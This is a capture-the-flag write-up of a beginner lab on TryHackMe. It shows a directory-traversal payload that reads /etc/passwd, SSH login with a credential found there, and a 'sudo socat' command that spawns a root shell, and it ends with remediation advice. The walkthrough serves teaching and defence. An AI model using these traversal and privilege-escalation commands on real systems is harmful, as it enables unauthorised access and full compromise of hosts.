# TryHackMe — Inclusion

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** Local File Inclusion (LFI) via directory traversal, credential discovery in `/etc/passwd` comments, `socat` sudo privilege escalation (GTFOBins)

> This writeup redacts flag values, keeping the method visible without handing over the room's answer directly.

## Summary

Inclusion is a deliberately beginner-friendly room designed to teach the fundamentals of **Local File Inclusion**. A simple "article viewer" web page takes a filename directly from a URL parameter with no validation, allowing straightforward directory traversal to read arbitrary files — including `/etc/passwd`, which (unusually, by design for this room) contains a plaintext password in a comment. That password provides SSH access, and privilege escalation is a direct application of a well-documented GTFOBins technique for `socat`.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

### Web Application — LFI Discovery

The site presented a simple "articles" page, with each article's "View Details" link structured as:

```
http://<target-ip>/article?name=<article-name>
```

The `name` parameter being used directly to determine which file's content to display is a strong indicator of a potential **Local File Inclusion** vulnerability.

## Initial Access

### Exploiting the LFI

Supplying a directory traversal sequence in place of a normal article name confirmed the vulnerability:

```
http://<target-ip>/article?name=../../../etc/passwd
```

This returned the full contents of `/etc/passwd`. Unusually, reviewing it closely revealed a **commented-out line** containing a plaintext credential — deliberately placed for this room to demonstrate the technique clearly:

```
falconfeast:x:1000:1000:falconfeast,,,:/home/falconfeast:/bin/bash
#falconfeast:rootpassword
```

### SSH Access

```bash
ssh falconfeast@<target-ip>
# password: rootpassword
```

This provided a shell as **`falconfeast`**, and `user.txt` was retrieved from the home directory (it could, in fact, also have been read directly via the same LFI, without ever needing SSH: `?name=../../../home/falconfeast/user.txt`).

## Privilege Escalation

Checking sudo permissions:

```bash
sudo -l
```

```
(root) NOPASSWD: /usr/bin/socat
```

**`socat`**, a general-purpose bidirectional data relay tool, is documented on [GTFOBins](https://gtfobins.github.io/gtfobins/socat/#sudo) as directly abusable for privilege escalation when permitted via sudo, since it can be used to connect standard input/output to an arbitrary executed process.

### Exploitation

```bash
sudo socat stdin exec:/bin/sh
```

This spawned a shell running as **root** (note: this particular invocation does not allocate a full interactive TTY, so the shell may not show a prompt, but commands still execute with root's privileges).

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Local File Inclusion | The application used a user-supplied parameter directly to determine which file to read, with no validation or path restriction | Never construct file paths directly from user input; use a strict allow-list mapping article names to their actual files, and canonicalize/validate any path before use |
| Credentials stored in `/etc/passwd` comments | A plaintext password was present as a comment in a system file readable by the LFI | Never store credentials in `/etc/passwd` or any other world-readable system file, commented or otherwise |
| Unsafe sudo rule on `socat` | `socat` is not sudo-safe — it can be used to spawn an arbitrary shell/process | Never grant sudo access to general-purpose utilities like `socat` without heavily restricting their usage; apply least privilege to sudo rules |

## Tools Used

- `nmap` — port/service scanning
- Web browser / `curl` — LFI exploitation via directory traversal
- `ssh` — remote access with recovered credentials
- `socat` (via sudo, per GTFOBins) — privilege escalation to root
